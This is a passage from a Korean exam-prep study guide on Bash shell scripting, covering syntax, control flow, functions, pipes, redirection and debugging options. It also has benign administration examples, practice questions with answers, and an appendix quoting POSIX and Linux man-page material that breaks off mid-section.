---
title: "쉘 스크립트(Shell Script)"
subject: 정처산기
track: 필기
과목: "정보시스템 기반 기술"
과목번호: 1
대영역: "응용 SW 기초 기술 활용"
대영역번호: 1
중영역: "운영체제 기초 활용"
중영역번호: 1
세세번호: 4
slug: "1_1_4_쉘_스크립트_Shell_Script"
outline_path: "docs/정처산기/필기/01_정보시스템기반기술/_outline.md"
prev: 1_1_3_운영체제_기본명령어.md
next: 1_2_1_프로토콜.md
related:
  - 1_1_1_운영체제_개념.md
  - 1_1_2_운영체제_종류_및_특징.md
  - 1_1_3_운영체제_기본명령어.md
est_read_min: 26
word_count_target: 9000
tags: ["정처산기", "필기", "정보시스템기반기술", "쉘스크립트"]
status: generated
generated_by: claude-opus-4-6
generated_at: "2026-04-14"
---

## 학습 목표

- 쉘 스크립트(Shell Script)의 개념과 작성 절차, 그리고 단일 명령어와의 차이를 설명할 수 있는가?
- shebang, 주석, 실행 권한 등 쉘 스크립트의 기본 구조를 정확히 파악하고 스크립트 파일을 실행할 수 있는가?
- 변수·매개변수·제어문·함수를 조합하여 반복 작업을 자동화하는 스크립트를 작성할 수 있는가?
- 파이프(Pipe)와 입출력 리다이렉션(Redirection)을 이용해 명령어 결과를 가공·저장할 수 있는가?
- `set -x`, `set -e` 등 디버깅 옵션과 테스트 명령을 활용하여 오류를 추적할 수 있는가?

## 1. 개념 정의

쉘 스크립트(Shell Script)는 운영체제의 명령어 해석기(Shell)가 실행할 수 있는 일련의 명령어와 제어 구조를 텍스트 파일 형태로 기술한 **인터프리터형 프로그램**이다. 사용자는 쉘이 이해하는 문법에 맞춰 단순 명령어 나열, 변수·제어문·함수 정의 등을 기술하고, 쉘은 이 파일을 한 줄씩 해석하여 순차적으로 실행한다. 유닉스(Unix)/리눅스(Linux) 계열에서는 주로 Bourne Again SHell(Bash)이 표준처럼 쓰이며, Windows에서는 Command Prompt의 배치 파일(Batch File, `.bat`)과 PowerShell 스크립트(`.ps1`)가 같은 역할을 담당한다. 쉘 스크립트는 컴파일 없이 즉시 실행된다는 점에서 C·Java 등 컴파일 언어와 구분되며, 주된 목적은 **반복 작업의 자동화(Automation)**, **시스템 관리(System Administration)**, **작업 흐름 제어(Workflow Control)** 이다.

이전 세세항목 [1_1_3 운영체제 기본명령어](1_1_3_운영체제_기본명령어.md)에서 다룬 단일 명령어가 "하나의 작업"을 수행한다면, 쉘 스크립트는 "여러 명령어의 조합과 흐름 제어"를 통해 복잡한 작업을 자동화한다는 점에서 본질적인 차이가 있다.

## 2. 배경과 필요성

초기 유닉스 시스템에서는 관리자가 같은 명령어 묶음을 하루에도 수십 번씩 입력해야 했다. 예컨대 로그 정리, 백업, 사용자 생성, 서비스 재시작과 같은 작업은 매번 동일한 절차로 반복되었다. 인간이 동일한 절차를 수작업으로 반복하면 **오타**와 **누락**이 필연적으로 발생하고, 결과의 재현성(Reproducibility)이 떨어진다. 이를 해결하기 위해 스티븐 본(Stephen Bourne)은 1979년 AT&T 벨 연구소에서 **Bourne Shell(`sh`)** 을 발표하였고, 이후 브라이언 폭스(Brian Fox)가 1989년 GNU 프로젝트를 위해 기능을 확장한 **Bash**를 공개하면서 쉘 스크립트가 사실상의 자동화 표준 언어로 자리 잡았다.

쉘 스크립트가 각광받는 이유는 다음과 같다.

1. **낮은 진입 장벽**: 이미 알고 있는 명령어를 그대로 나열하는 것만으로도 스크립트가 된다. 새로운 문법을 별도로 학습할 부담이 적다.
2. **즉시 실행**: 컴파일 과정이 없어 수정과 시험 주기(Test Cycle)가 매우 짧다.
3. **운영체제 친화적**: 파일·프로세스·네트워크 관련 시스템 명령에 직접 접근할 수 있어 시스템 관리에 최적화되어 있다.
4. **이식성(Portability)**: POSIX 표준을 준수하면 대부분의 유닉스 계열에서 수정 없이 동일한 스크립트가 동작한다.

## 3. 원리와 구성요소

쉘 스크립트의 실행 원리는 "파일 읽기 → 토큰 분리 → 명령어 해석 → 자식 프로세스 실행"의 흐름으로 요약된다. 사용자가 스크립트를 실행하면 커널(Kernel)은 파일의 첫 줄을 확인하고, shebang(`#!`)이 있으면 그 뒤에 지정된 인터프리터를 호출한다. 이 인터프리터가 스크립트 내용을 순차적으로 읽어 들이며 해석하고, 필요할 때마다 하위 프로세스를 생성해 명령어를 실행한다.

```mermaid
flowchart TD
    U[사용자] -->|실행 요청| K["커널(Kernel)"]
    K -->|shebang 확인| S["Shell 인터프리터"]
    S -->|한 줄씩 해석| P["명령어 파서(Parser)"]
    P -->|내장 명령| B[Builtin 실행]
    P -->|외부 명령| F["fork() / exec()"]
    F --> C["자식 프로세스"]
    C -->|종료 상태| S
    S -->|최종 종료 코드| U
```

### 3.1. shebang과 실행 경로

스크립트 파일 최상단에 위치하는 `#!/bin/bash` 같은 줄을 shebang 또는 hashbang이라고 한다. shebang이 있으면 커널이 지정된 인터프리터를 자동 호출해 주므로 사용자는 `./myscript.sh` 형태로 바로 실행할 수 있다. shebang이 없으면 현재 쉘이 스크립트를 해석하게 되며, 이식성이 떨어질 수 있다.

### 3.2. 파일 권한과 실행

리눅스에서 파일은 읽기(r), 쓰기(w), 실행(x) 권한을 가지며, 스크립트를 실행하려면 실행 권한이 필요하다. `chmod +x script.sh` 명령으로 권한을 부여한다.

### 3.3. 환경과 컨텍스트

쉘 스크립트는 보통 **서브쉘(Sub-shell)** 에서 실행되어 부모 쉘의 환경을 변경하지 않는다. 부모 쉘의 환경 자체를 바꾸고 싶다면 `source script.sh` 또는 `. script.sh` 형식으로 현재 쉘에서 직접 해석시켜야 한다.

## 4. 분류·종류·비교

대표적인 쉘과 스크립트 언어를 비교하면 다음과 같다.

| 쉘 | 대표 확장자 | 운영체제 | 특징 |
| --- | --- | --- | --- |
| Bourne Shell(`sh`) | `.sh` | Unix 전반 | 쉘 스크립트의 원형, POSIX 표준의 기반 |
| Bash(`bash`) | `.sh` | Linux 기본, macOS | Bourne Shell 상위호환, 배열·연관배열 지원 |
| C Shell(`csh`) | `.csh` | BSD 계열 | C 언어 유사 문법, 대화형에 강점 |
| Korn Shell(`ksh`) | `.ksh` | AT&T 계열 | 본(Bourne)과 C Shell 기능 통합 |
| Z Shell(`zsh`) | `.zsh` | macOS 기본 | 자동완성·테마 확장 풍부 |
| Cmd Batch | `.bat`, `.cmd` | Windows | 단순 명령어 배치 처리 |
| PowerShell | `.ps1` | Windows/크로스플랫폼 | 객체 기반 파이프라인, .NET 연동 |

본(Bourne) 계열과 PowerShell의 가장 큰 차이는 **파이프를 통과하는 데이터 형식**이다. 본 계열은 파이프라인에 텍스트 스트림이 흐르므로 `awk`, `sed`, `grep` 같은 텍스트 처리 명령과 궁합이 좋은 반면, PowerShell은 .NET 객체(Object)가 흘러 속성·메서드 접근이 가능하다.

## 5. 상세 설명

### 5.1. 기본 구조: shebang, 주석, 실행

가장 단순한 형태의 스크립트는 다음과 같이 작성한다.

```bash
#!/bin/bash
# hello.sh — 첫 쉘 스크립트 예시
echo "Hello, Shell Script!"   # 표준 출력으로 문자열 출력
```

저장 후 실행 권한을 부여하고 실행한다.

```bash
chmod +x hello.sh        # 실행 권한 부여(u+x 동일)
./hello.sh               # 현재 디렉터리 기준 실행
# 결과: Hello, Shell Script!
```

`#`로 시작하는 줄은 주석(Comment)이며 첫 줄의 `#!`만이 shebang으로 해석된다. 여러 줄 주석은 `: <<'EOF' ... EOF` 형태의 히어닥(Here Document)으로도 구현할 수 있다.

### 5.2. 변수(Variable)와 매개변수(Parameter)

변수는 `이름=값` 형태로 선언하며, **등호 좌우에 공백을 두면 오류**가 발생한다는 점이 중요하다. 변수 참조는 `$이름` 또는 `${이름}`을 사용한다.

```bash
#!/bin/bash
name="민수"
greeting="안녕하세요, ${name}님"
echo "$greeting"
# 결과: 안녕하세요, 민수님
```

변수는 기본적으로 **지역 변수(Local Variable)** 로 취급되며, `export` 명령으로 자식 프로세스까지 전달되는 **환경 변수(Environment Variable)** 로 승격할 수 있다.

```bash
export PATH="$PATH:/opt/myapp/bin"   # 환경 변수 PATH 확장
echo "$PATH"
```

스크립트 외부에서 전달되는 인자는 **위치 매개변수(Positional Parameter)** 로 참조한다.

| 변수 | 의미 |
| --- | --- |
| `$0` | 실행된 스크립트 파일명 |
| `$1`, `$2`, ... | 첫 번째·두 번째 ... 인자 |
| `$#` | 전달된 인자의 개수 |
| `$@` | 전체 인자 목록(개별 인용) |
| `$*` | 전체 인자 목록(단일 문자열) |
| `$?` | 직전 명령의 종료 상태(Exit Status) |
| `$$` | 현재 프로세스 ID(PID) |
| `$!` | 백그라운드 실행된 마지막 프로세스 ID |

```bash
#!/bin/bash
# args.sh
echo "실행 파일: $0"
echo "인자 개수: $#"
echo "첫 번째 인자: $1"
echo "모든 인자: $@"

# 실행: ./args.sh 사과 배 감
# 결과:
# 실행 파일: ./args.sh
# 인자 개수: 3
# 첫 번째 인자: 사과
# 모든 인자: 사과 배 감
```

#### 5.2.1. 배열과 산술 연산

단일 값 변수 외에 Bash는 **인덱스 배열(Indexed Array)** 과 **연관 배열(Associative Array)** 을 지원하며, `$(( ... ))` 형태의 **산술 확장(Arithmetic Expansion)** 으로 수치 계산을 수행한다.

**인덱스 배열**은 0부터 시작하는 정수 인덱스를 사용하며, 공백으로 원소를 구분해 선언한다.

```bash
arr=(apple banana cherry)       # 선언 (공백 구분)
echo "${arr[0]}"                 # apple       (0-based)
echo "${arr[@]}"                 # apple banana cherry  (전체)
echo "${#arr[@]}"                # 3           (길이)
arr+=(date)                      # 원소 추가
unset 'arr[1]'                   # banana 제거 (인덱스는 고정, 공백 발생)
```

`unset` 후에도 기존 인덱스는 재정렬되지 않으므로, 순차 순회 시 `${arr[@]}` 를 통해 유효한 원소만 접근하는 방식이 안전하다.

**연관 배열**은 문자열 키를 인덱스로 사용하며 Bash 4.0 이상에서 `declare -A` 로 먼저 선언해야 한다.

```bash
declare -A user
user[name]="alice"
user[age]=30
echo "${user[name]} - ${user[age]}"     # alice - 30
```

**산술 연산**은 `$(( ... ))` 안에서 수행하며, C 언어와 유사한 연산자(`+`, `-`, `*`, `/`, `%`, `**`, `?:`, 비교 연산자 등)를 제공한다.

```bash
a=5; b=3
echo $((a + b))          # 8
echo $((a ** b))         # 125   (거듭제곱)
echo $((a > b ? a : b))  # 5     (삼항 연산자)
((c = a * b))            # 대입도 가능 (c=15)
```

산술 컨텍스트 안에서는 변수 앞에 `$` 를 붙이지 않아도 된다. 대입 자체는 `let "c = a * b"` 또는 `((c = a * b))` 형태로도 가능하며, 후자가 POSIX 외 확장이지만 가독성이 더 좋아 실무에서 널리 쓰인다.

### 5.3. 제어문

#### 5.3.1. 조건문 `if`

```bash
#!/bin/bash
# grade.sh
score=$1
if [ "$score" -ge 90 ]; then
  echo "A 등급"
elif [ "$score" -ge 80 ]; then
  echo "B 등급"
elif [ "$score" -ge 70 ]; then
  echo "C 등급"
else
  echo "재시험"
fi
```

`[ ]`는 POSIX 표준 테스트 명령이며, `[[ ]]`는 Bash 확장형으로 패턴 매칭·논리 연산자를 보다 유연하게 지원한다. `-eq`, `-ne`, `-lt`, `-le`, `-gt`, `-ge`는 **정수 비교**에, `=`, `!=`, `-z`, `-n`은 **문자열 비교**에 사용한다. 파일 검사에는 `-e`(존재), `-f`(일반 파일), `-d`(디렉터리), `-r/-w/-x`(권한) 등이 쓰인다.

#### 5.3.2. 반복문 `for`와 `while`

```bash
#!/bin/bash
# loop.sh — for 예시
for fruit in 사과 배 감 귤; do
  echo "과일: $fruit"
done

# C 스타일 for 문
for ((i=1; i<=5; i++)); do
  echo "회차 $i"
done

# while 예시: 파일을 한 줄씩 읽기
while IFS= read -r line; do
  echo "읽은 줄: $line"
done < /etc/hostname
```

`until` 문은 `while`과 반대로 조건이 참이 될 때까지 반복한다. `break`로 즉시 탈출하고, `continue`로 다음 반복으로 건너뛸 수 있다.

#### 5.3.3. 다중 분기 `case`

```bash
#!/bin/bash
# menu.sh
read -p "명령 입력(start/stop/status): " cmd
case "$cmd" in
  start)   echo "서비스 시작" ;;
  stop)    echo "서비스 중지" ;;
  status)  echo "서비스 상태 확인" ;;
  *)       echo "알 수 없는 명령" ;;
esac
```

`case` 문은 문자열 패턴(`*`, `?`, `[]`)을 허용하여 `if-elif` 사슬보다 가독성이 좋다.

```mermaid
flowchart TD
    A[입력값] --> B{if 조건?}
    B -->|참| C[분기 1]
    B -->|거짓| D{elif 조건?}
    D -->|참| E[분기 2]
    D -->|거짓| F[else 분기]
    C --> G[종료]
    E --> G
    F --> G
```

### 5.4. 함수(Function)

함수는 스크립트 내 코드 재사용을 위한 핵심 구조이다. 선언 문법은 두 가지가 있다.

```bash
#!/bin/bash
# function.sh
greet() {
  local name=$1              # local 키워드로 함수 지역 변수 선언
  echo "안녕하세요, ${name}님"
}

function add {               # function 키워드 사용 형식
  local a=$1
  local b=$2
  echo $((a + b))
}

greet "민수"
result=$(add 3 5)
echo "합: $result"
# 결과:
# 안녕하세요, 민수님
# 합: 8
```

함수 내부에서 `$1`, `$2`는 스크립트 인자가 아니라 **함수 인자**를 의미한다. 함수의 "반환값"은 `return`으로 지정되며 이는 0~255 범위의 **종료 상태**일 뿐, 문자열·숫자를 돌려주려면 `echo`로 출력해 호출 측에서 명령 치환(`$(...)`)으로 받는 방식을 쓴다.

### 5.5. 입출력 리다이렉션과 파이프

쉘은 모든 프로세스에 세 개의 기본 파일 디스크립터(File Descriptor)를 부여한다. 표준 입력(STDIN, 0), 표준 출력(STDOUT, 1), 표준 오류(STDERR, 2)이다. 리다이렉션 연산자는 이 흐름을 파일로 돌리거나 다른 스트림에 병합한다.

| 연산자 | 의미 |
| --- | --- |
| `>` | STDOUT을 파일로 덮어쓰기 |
| `>>` | STDOUT을 파일에 추가 |
| `<` | 파일을 STDIN으로 입력 |
| `2>` | STDERR을 파일로 |
| `2>&1` | STDERR을 STDOUT으로 합치기 |
| `&>` | STDOUT·STDERR을 함께 |
| `|` | 앞 명령의 STDOUT을 뒤 명령의 STDIN으로 연결 |

```bash
# 로그에 출력/오류 동시에 기록
./app.sh > app.log 2>&1

# 파이프로 처리 단계 연결
cat access.log | grep "ERROR" | awk '{print $1}' | sort -u > error_ips.txt
```

```mermaid
sequenceDiagram
    participant cat as cat access.log
    participant grep as grep "ERROR"
    participant awk as awk '{print $1}'
    participant sort as sort -u
    participant file as error_ips.txt
    cat->>grep: STDOUT(텍스트 줄)
    grep->>awk: 필터링된 줄
    awk->>sort: IP 주소 컬럼
    sort->>file: 중복 제거 결과 저장
```

파이프는 여러 개의 단순 명령어를 조합해 복잡한 데이터 처리 파이프라인을 구성하는 유닉스 철학의 핵심이다. 각 명령은 독립 프로세스로 동시에 실행되며, 앞 명령의 STDOUT이 뒤 명령의 STDIN으로 스트리밍된다.

### 5.6. 테스트 명령 심화

```bash
# 문자열 비교
if [ -z "$VAR" ]; then echo "비어 있음"; fi
if [ -n "$VAR" ]; then echo "값 있음"; fi

# 파일 존재 검사
if [ -e "/etc/passwd" ]; then echo "파일 존재"; fi
if [ -d "/var/log" ]; then echo "디렉터리 존재"; fi

# 복합 조건(POSIX 방식)
if [ "$a" -gt 0 ] && [ "$a" -lt 10 ]; then
  echo "한 자리 양수"
fi

# Bash 확장형 [[ ]]
if [[ "$name" == user_* ]]; then
  echo "user_ 접두사 일치"
fi
```

`[[ ]]`는 `&&`, `||`, `!` 논리 연산자와 glob·정규표현식(`=~`)을 그대로 사용할 수 있어 Bash 전용 스크립트에서는 `[[ ]]`가 권장된다.

### 5.7. 디버깅 기법

스크립트의 버그를 추적하려면 다음 옵션이 유용하다.

| 옵션 | 효과 |
| --- | --- |
| `set -x` | 실행되는 명령과 치환 결과를 상세 출력 |
| `set -e` | 명령 하나라도 0이 아닌 종료 코드를 내면 즉시 종료 |
| `set -u` | 정의되지 않은 변수 참조 시 오류 |
| `set -o pipefail` | 파이프라인 중간 실패를 최종 종료 코드에 반영 |
| `bash -n script.sh` | 문법 검사만(실행 없음) |
| `bash -x script.sh` | 스크립트 전체를 디버그 모드로 실행 |

```bash
#!/bin/bash
set -euo pipefail         # 안전 모드: 실패·미정의·파이프오류 감지
set -x                    # 디버그 로그 시작
name=$1                   # $1이 비면 set -u로 오류
echo "처리 대상: $name"
set +x                    # 디버그 로그 종료
```

`trap`을 사용하면 스크립트 종료 시 자원 정리를 보장할 수 있다.

```bash
tmpfile=$(mktemp)
trap 'rm -f "$tmpfile"' EXIT    # 어떤 경로로 종료되든 임시파일 삭제
```

### 5.8. 실제 활용 예시

#### 5.8.1. 디렉터리 백업 스크립트

```bash
#!/bin/bash
# backup.sh — 지정 디렉터리를 tar.gz로 압축 백업
set -euo pipefail

SRC=${1:-/var/www}
DEST=${2:-/backup}
TS=$(date +%Y%m%d_%H%M%S)
NAME="backup_${TS}.tar.gz"

if [ ! -d "$SRC" ]; then
  echo "원본 디렉터리가 없습니다: $SRC" >&2
  exit 1
fi

mkdir -p "$DEST"
tar -czf "${DEST}/${NAME}" -C "$(dirname "$SRC")" "$(basename "$SRC")"
echo "백업 완료: ${DEST}/${NAME}"
```

#### 5.8.2. 로그 로테이션 축약판

```bash
#!/bin/bash
# rotate.sh — 7일 이상 로그를 gzip 후 30일 이상은 삭제
LOG_DIR="/var/log/myapp"

find "$LOG_DIR" -type f -name "*.log" -mtime +7  -exec gzip {} \;
find "$LOG_DIR" -type f -name "*.gz" -mtime +30 -delete

echo "$(date) 로그 로테이션 완료" >> "$LOG_DIR/rotate.log"
```

#### 5.8.3. 다중 서버 상태 확인

```bash
#!/bin/bash
# health.sh — 서버 목록을 읽어 순차 ping
SERVERS=(web1 web2 db1 cache1)

for host in "${SERVERS[@]}"; do
  if ping -c 1 -W 1 "$host" &>/dev/null; then
    echo "[$host] UP"
  else
    echo "[$host] DOWN"
  fi
done
```

이처럼 **반복**과 **조건**과 **파이프**를 조합하면, 단일 명령어로는 불가능한 자동화 작업을 수십 줄 이내로 구현할 수 있다.

## 6. 실무·시험 관점

### 6.1. 정처산기 출제 포인트

쉘 스크립트 영역은 전통적으로 다음 유형이 출제된다.

1. **변수 선언 문법**: `A=10`이 정답이고 `A = 10`은 오답. 공백 유무가 핵심이다.
2. **위치 매개변수**: `$0`이 스크립트 이름, `$#`이 인자 개수, `$?`가 직전 종료 코드임을 묻는 문제.
3. **제어문 키워드**: `if ... then ... fi`, `case ... esac`, `for ... do ... done`과 같이 반드시 **닫는 키워드**가 짝을 이룬다.
4. **파이프·리다이렉션**: `>`는 덮어쓰기, `>>`는 추가. `2>&1`은 STDERR을 STDOUT으로 합치는 의미.
5. **shebang**: `#!/bin/bash`가 반드시 **첫 줄**에 위치해야 한다는 점.
6. **파일 권한**: `chmod +x`로 실행 권한이 부여되어야 스크립트를 `./file.sh`로 실행할 수 있다는 점.

문제의 선택지에는 흔히 `echo`와 `print`, `$VAR`과 `${VAR}` 같은 유사 표기가 섞여 출제되므로 공식 표기법을 정확히 암기해 두어야 한다.

### 6.2. 실무 활용

현장에서는 배포 자동화, 컨테이너 이미지 빌드(`Dockerfile`의 `RUN` 절), CI/CD 파이프라인의 단계 정의, 시스템 운영 점검, 백업, 로그 관리 등 거의 모든 곳에 쉘 스크립트가 쓰인다. 최근에는 YAML 기반 IaC와 함께 사용되지만, 세부 작업 단계는 여전히 Bash로 기술되는 경우가 많다. 복잡한 분기·에러 처리·JSON 파싱이 필요한 경우 Python·Go로 넘어가는 것이 일반적이다.

## 7. 자주 틀리는 점 · 암기 포인트

- **변수 대입의 공백 금지**: `A=1`은 맞고 `A = 1`은 "A라는 명령을 찾을 수 없음" 오류가 난다.
- **비교 연산자 구분**: 정수는 `-eq`, `-lt`, `-gt`, 문자열은 `=`, `!=`. 반대로 쓰면 예기치 못한 결과가 나온다.
- **`[`와 `[[` 차이**: POSIX 이식성이 필요하면 `[ ]`, Bash 전용이면 `[[ ]]`. `[[ ]]` 안에서는 `&&`, `||`, `=~`가 동작한다.
- **쌍 키워드**: `if-fi`, `case-esac`, `for/while-done`. 열고 닫는 키워드를 외워야 한다.
- **종료 코드**: 0은 성공, 1 이상은 실패. `$?`로 직전 상태를 확인.
- **shebang ≠ 주석**: `#!/bin/bash`는 커널이 해석하는 지시자이며 반드시 첫 줄 제일 왼쪽에 위치해야 한다.
- **서브쉘 격리**: 스크립트 안에서 `cd`, `export`를 해도 부모 쉘의 환경은 변하지 않는다. 바꾸려면 `source`를 써야 한다.
- **파이프와 `&&` 차이**: `|`는 STDOUT을 넘기고, `&&`는 앞 명령이 성공(종료 코드 0)했을 때만 뒷 명령을 실행한다.
- 두문자 암기: **"쉐·인·변·종·디"**(쉐뱅·인자·변수·종료·디버그) — 쉐뱅(`#!/bin/bash`) · 인자($1…$#) · 변수(`=` 공백 금지) · 종료 코드($?) · 디버그(`set -x/-e`). ※ 다른 세세항목의 한국어 두문자 스타일("생준실대종" 등)과 통일한 표기이며, 영문 "SAVED"(Shebang·Args·Variable·Exit·Debug)는 보조 기억법으로만 활용한다.

## 8. 연습 문제

### 문제 1 (4지선다)

다음 중 쉘 스크립트의 첫 줄에 기술하는 `#!/bin/bash`에 대한 설명으로 가장 옳은 것은?

① Bash 주석이며 실제 실행에는 아무런 영향을 주지 않는다.  
② 커널이 해석하여 해당 인터프리터를 호출하도록 지시하는 shebang이다.  
③ 스크립트 실행 권한을 자동으로 부여해 주는 내장 명령이다.  
④ 파일 인코딩을 UTF-8로 강제하는 메타 정보이다.  

**[정답]** ②  
**해설:** `#!/bin/bash`는 shebang(혹은 hashbang)이라 하며, 파일의 첫 두 바이트가 `#!`일 때 커널은 그 뒤에 지정된 인터프리터를 호출하여 스크립트를 실행한다. 주석처럼 보이지만 커널에 의해 의미 있게 처리된다. 권한 부여나 인코딩과는 무관하다.

### 문제 2 (4지선다)

아래 Bash 스크립트의 실행 결과로 올바른 것은?

```bash
#!/bin/bash
num=3
if [ "$num" -gt 1 ] && [ "$num" -lt 5 ]; then
  echo "OK"
else
  echo "NG"
fi
```

① 에러 발생  
② `OK`  
③ `NG`  
④ 아무것도 출력되지 않는다  

**[정답]** ②  
**해설:** `num=3`은 1보다 크고 5보다 작으므로 두 조건이 모두 참이다. `&&`로 연결된 두 테스트가 모두 성공하면 `if` 본문이 실행되어 `OK`가 출력된다. `-gt`, `-lt`는 정수 비교용 연산자이며, 두 테스트는 각각 정상적으로 평가된다.

### 문제 3 (4지선다)

다음 중 쉘 스크립트에서 표준 출력과 표준 오류를 모두 `result.log` 파일에 기록하려는 올바른 리다이렉션은?

① `cmd > result.log 2> result.log`  
② `cmd > result.log 2>&1`  
③ `cmd | result.log`  
④ `cmd 2 > result.log 1 > result.log`  

**[정답]** ②  
**해설:** `2>&1`은 "파일 디스크립터 2(STDERR)를 현재 1(STDOUT)이 가리키는 곳으로 복제"한다는 의미이다. 앞에서 `> result.log`로 STDOUT을 파일로 돌려두었기 때문에, 뒤의 `2>&1`로 STDERR도 동일 파일로 합쳐진다. ①처럼 동일 파일을 따로 리다이렉트하면 두 스트림이 서로를 덮어쓸 수 있어 안전하지 않다. ③은 파이프 뒤에 파일을 쓸 수 없고, ④는 공백과 디스크립터 표기가 모두 잘못되었다.

### 문제 4 (4지선다)

다음 Bash 코드의 출력 결과는?

```bash
#!/bin/bash
sum() {
  local a=$1
  local b=$2
  echo $((a + b))
}
r=$(sum 10 20)
echo "R=$r"
```

① `R=` (빈 값)  
② `R=10 20`  
③ `R=30`  
④ 문법 오류로 실행되지 않는다  

**[정답]** ③  
**해설:** 함수 `sum`은 두 인자를 받아 `$((a + b))`로 산술 연산한 결과를 `echo`로 출력한다. 호출 측은 `$( ... )` 명령 치환을 이용해 함수가 출력한 "30"을 변수 `r`에 저장하므로 `R=30`이 출력된다. Bash 함수에서 결과를 돌려주는 관용구이다.

### 문제 5 (약술형)

**문항:** 쉘 스크립트 디버깅 옵션 중 `set -e`와 `set -x`의 역할을 각각 설명하고, 두 옵션을 함께 사용하는 것이 실무에서 권장되는 이유를 기술하시오.

**[정답]**  
`set -e`는 스크립트 실행 중 어떤 명령이라도 0이 아닌 종료 상태(실패)를 반환하면 스크립트 전체를 즉시 종료시키는 옵션이다. 이로써 오류가 발생한 이후의 후속 명령이 잘못된 상태에서 실행되는 것을 차단할 수 있다. `set -x`는 실행되는 각 명령과 변수 치환 결과를 표준 오류로 출력하여, 어느 지점에서 어떤 명령이 수행되었는지 추적할 수 있게 한다.  
두 옵션을 함께(`set -ex` 또는 `set -euo pipefail`) 사용하면, 오류가 발생한 즉시 스크립트가 중단되고 그 시점까지 실행된 명령의 흐름을 로그로 확인할 수 있어, 시스템 상태를 비가역적으로 망가뜨리지 않으면서도 문제의 원인을 빠르게 파악할 수 있다. 특히 배포·백업 등 실패 시 피해가 큰 자동화 스크립트에서 표준적으로 권장되는 안전 패턴이다.

## 9. 부록: 표준·원전 심화 (Spec B L3)

본 부록은 Linux man-pages 6.16 (`pipe(7)`, `signal(7)`, `standards(7)`), IEEE Std 1003.1-2017(POSIX.1-2017, 별칭 SUSv4 2018 edition)의 XCU(Shell and Utilities) 장, GeeksforGeeks "Introduction to Operating System"(2026-04-14 개정본), TTA 정보통신용어사전의 "셸 스크립트(shell script)" 항목(word_seq 055524-3) 등 1차 자료에서 쉘 스크립트 관련 개념을 엄선하여 수록한다. 본문 §1-§8이 "쉘 스크립트를 어떻게 쓰는가(How-to)"에 초점을 맞춘다면, 부록 §9는 "쉘 스크립트가 어떤 표준 위에서 동작하는가(Why and What spec)"에 초점을 맞춘다. 정처산기 필기 관점에서는 §9.2 POSIX Shell 표준 단원과 §9.5 심화 박스(bashism, strict mode, shellshock)의 개념 정의가 핵심이고, 실무 관점에서는 §9.3 Shell 비교 표와 §9.4의 Shell expansions·signal 관련 다이어그램이 즉시 실전에 도움이 된다. 분량이 크지만 각 절이 독립적으로 읽히도록 설계하였으므로, 시험 직전에는 §9.1 발췌 다섯 블록과 §9.6 연습문제만 훑어도 충분한 복습 효과를 얻을 수 있다.

### 9.1 POSIX·Linux man 원전 발췌

각 블록은 원문 발췌와 번역·의역을 병기하고, 본문의 어느 절과 대응되는지를 "본문 연결" 항목으로 표시한다. 번역은 원문의 정확성을 훼손하지 않는 범위 안에서 한국어 문장 구조에 맞게 다듬었으며, 괄호 안의 영문은 원전 용어를 보존한다.

#### 9.1.1 POSIX Shell and Utilities — IEEE Std 1003.1-2017(SUSv4 2018 edition) XCU 장

**원문 요지(IEEE Std 1003.1-2017, Volume XCU "Shell and Utilities"):**

> "The Shell Command Language volume (XCU) defines the Shell Command Language and specifies the sh utility and related features. It describes the programming language facilities that utilities such as the POSIX sh must provide, including parameter expansion, command substitution, arithmetic expansion, and pathname expansion, as well as a set of standard utilities."

**번역(요약):** POSIX.1-2017의 XCU 볼륨은 셸 명령어 언어(Shell Command Language)를 규정한다. 여기에는 POSIX 준수 `sh` 유틸리티가 반드시 제공해야 하는 매개변수 확장(parameter expansion), 명령 치환(command substitution), 산술 확장(arithmetic expansion), 경로명 확장(pathname expansion) 등 프로그래밍 언어 수준의 기능이 포함된다. XCU는 2001년 POSIX.1-2001로 통합되기 전까지 별도의 POSIX.2(IEEE Std 1003.2-1992) 표준으로 발행되었으나, 현재는 POSIX.1 하에 통합되어 있다.

**해설 요점:**

- POSIX `sh` 는 "최소 공통 분모" 셸 언어이며, Bash·ksh·dash 등이 공통 준수한다.
- XCU 표준에 정의되지 않은 기능(예: `[[ ... ]]`, 배열, `$'...'` ANSI-C 따옴표)은 POSIX 밖의 bashism이다.
- 이식 가능한 스크립트를 작성하려면 shebang을 `#!/bin/sh`로 지정하고 XCU에 정의된 기능만 사용한다.

**본문 연결:** §4 "분류·종류·비교", §5.7 "디버깅 기법", §6.1 "정처산기 출제 포인트".

#### 9.1.2 pipe(7) — Linux man-pages 6.16

**원문 발췌(`man 7 pipe`):**

> "Pipes and FIFOs (also known as named pipes) provide a unidirectional interprocess communication channel. A pipe has a read end and a write end. Data written to the write end of a pipe can be read from the read end of the pipe... The communication channel provided by a pipe is a byte stream: there is no concept of message boundaries... If all file descriptors referring to the read end of a pipe have been closed, then a write(2) will cause a SIGPIPE signal to be generated for the calling process. If the calling process is ignoring this signal, then write(2) fails with the error EPIPE."

**번역(요약):** 파이프(pipe)와 FIFO(명명된 파이프, named pipe)는 단방향(unidirectional) 프로세스 간 통신 채널을 제공한다. 파이프는 읽기 끝(read end)과 쓰기 끝(write end)을 가지며, 쓰기 끝에 기록된 데이터는 읽기 끝에서 읽을 수 있다. 파이프가 제공하는 통신 채널은 바이트 스트림(byte stream)이며, 메시지 경계(message boundaries)의 개념은 없다. 파이프의 모든 읽기 끝 파일 디스크립터가 닫힌 상태에서 `write(2)`를 시도하면 호출 프로세스에 `SIGPIPE` 시그널이 발생한다. 호출 프로세스가 이 시그널을 무시(ignore)하고 있으면 `write(2)` 는 `EPIPE` 오류로 실패한다.

**해설 요점:**

- 파이프라인 `cmd1 | cmd2` 에서 `cmd2`가 종료된 뒤 `cmd1`이 계속 쓰려 하면 `SIGPIPE`가 발생한다. 이것이 `head -n 10` 같은 명령 앞에 긴 파이프를 붙였을 때 상위 명령이 조용히 종료되는 이유다.
- Linux 2.6.11 이후 파이프 용량(pipe capacity)은 16 페이지(대부분의 시스템에서 65,536바이트). `fcntl(2)` `F_GETPIPE_SZ`/`F_SETPIPE_SZ`로 조회·설정 가능.
- POSIX.1은 `PIPE_BUF`(≥512바이트) 이하의 쓰기가 원자적(atomic)이라고 요구한다. Linux의 `PIPE_BUF`는 4096바이트.

**본문 연결:** §5.5 "입출력 리다이렉션과 파이프", §5.7(`set -o pipefail`).

#### 9.1.3 signal(7) — Linux man-pages 6.16

**원문 발췌(`man 7 signal`):**

